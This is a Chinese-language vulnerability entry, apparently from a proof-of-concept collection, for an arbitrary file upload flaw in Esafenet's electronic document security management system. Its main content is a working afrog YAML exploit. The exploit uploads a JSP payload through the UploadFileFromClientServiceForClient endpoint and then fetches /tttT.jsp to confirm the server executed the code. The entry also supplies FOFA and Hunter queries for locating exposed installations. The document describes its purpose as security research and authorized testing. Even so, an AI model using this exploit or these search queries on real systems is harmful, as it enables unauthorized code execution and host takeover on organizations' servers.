---
title: 'esafenet-uploadfilefromclientserviceforclient-fileupload: 亿赛通 电子文档安全管理系统 UploadFileFromClientServiceForClient 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 亿赛通 电子文档安全管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-uploadfilefromclientserviceforclient-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/EAtdsRb-frfvoVqjA_yLCpFVbEm2ob6j2isTgT2AV1VkgEGB-xbbO31eQgZVqVcHrzLEe1FSzg-YPvzIrwlLM1HytPr2T2tvlgH7WnF8WrCjL6xA-2p7pui_TWpRBgWJnZtVmFZG_RtgqqFEKTjR04MeaL_1ZL2lGPHvlai7cqSQG20GPhp0M-cq8mjaTn8_PGb-AEPIZVcoe-6X
references:
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%BA%BF%E8%B5%9B%E9%80%9A%20UploadFileFromClientServiceForClient%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqif4ck.github.io/codeaudit/2023/09/articles/2d6e04e436b4b308/
- https://zhuanlan.zhihu.com/p/651945065
- https://stack.chaitin.com/vuldb/detail/78e7fc88-914c-4995-b1ff-f5df7718494d
- https://www.cnblogs.com/fuchangjiang/p/17718451.html
- https://blog.luckytain.com/?p=137
- https://avd.aliyun.com/detail?id=AVD-2023-1678126
- https://cn-sec.com/archives/2052528.html
- https://blog.csdn.net/zkaqlaoniao/article/details/135262103
- https://www.ihonker.com/thread-32698-1-1.html
---

# esafenet-uploadfilefromclientserviceforclient-fileupload: 亿赛通 电子文档安全管理系统 UploadFileFromClientServiceForClient 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EAtdsRb-frfvoVqjA_yLCpFVbEm2ob6j2isTgT2AV1VkgEGB-xbbO31eQgZVqVcHrzLEe1FSzg-YPvzIrwlLM1HytPr2T2tvlgH7WnF8WrCjL6xA-2p7pui_TWpRBgWJnZtVmFZG_RtgqqFEKTjR04MeaL_1ZL2lGPHvlai7cqSQG20GPhp0M-cq8mjaTn8_PGb-AEPIZVcoe-6X) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：亿赛通 电子文档安全管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

亿赛通 电子文档安全管理系统 UploadFileFromClientServiceForClient 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器中，获取主机权限fofa: app="亿赛通-电子文档安全管理系统"hunter: web.title="电子文档安全管理系统"

## PoC

```yaml
id: esafenet-uploadfilefromclientserviceforclient-fileupload

info:
  name: 亿赛通 电子文档安全管理系统 UploadFileFromClientServiceForClient 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    亿赛通 电子文档安全管理系统 UploadFileFromClientServiceForClient 接口存在任意文件上传漏洞，攻击者通过漏洞可以上传任意文件到服务器中，获取主机权限
    fofa: app="亿赛通-电子文档安全管理系统"
    hunter: web.title="电子文档安全管理系统"
  reference:
    - https://mp.weixin.qq.com/s/CtgmNreh-32RyAJgBQsmrA
  tags: esafenet,fileupload
  created: 2023/09/05

set:
  r2: randomInt(40000, 44800)
  r3: randomInt(40000, 44800)
rules:
  r0:
    request:
      method: POST
      path: /CDGServer3/UploadFileFromClientServiceForClient?AFMALANMJCEOENIBDJMKFHBANGEPKHNOFJBMIFJPFNKFOKHJNMLCOIDDJGNEIPOLOKGAFAFJHDEJPHEPLFJHDGPBNELNFIICGFNGEOEFBKCDDCGJEPIKFHJFAOOHJEPNNCLFHDAFDNCGBAEELJFFHABJPDPIEEMIBOECDMDLEPBJGBGCGLEMBDFAGOGM
      body: |
        <%out.print({{r2}} * {{r3}});new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /tttT.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(string(r2 * r3)))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_esafenet-uploadfilefromclientserviceforclient-fileupload-亿赛通-电子文档安全管理系统-uploadfilefromclie.yaml`](../../pocs/2025/2025_esafenet-uploadfilefromclientserviceforclient-fileupload-亿赛通-电子文档安全管理系统-uploadfilefromclie.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/esafenet-uploadfilefromclientserviceforclient-fileupload.yaml
- https://github.com/ibaiw/2023Hvv/blob/main/%E4%BA%BF%E8%B5%9B%E9%80%9A%20UploadFileFromClientServiceForClient%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://peiqif4ck.github.io/codeaudit/2023/09/articles/2d6e04e436b4b308/
- https://zhuanlan.zhihu.com/p/651945065
- https://stack.chaitin.com/vuldb/detail/78e7fc88-914c-4995-b1ff-f5df7718494d
- https://www.cnblogs.com/fuchangjiang/p/17718451.html
- https://blog.luckytain.com/?p=137
- https://avd.aliyun.com/detail?id=AVD-2023-1678126
- https://cn-sec.com/archives/2052528.html
- https://blog.csdn.net/zkaqlaoniao/article/details/135262103
- https://www.ihonker.com/thread-32698-1-1.html
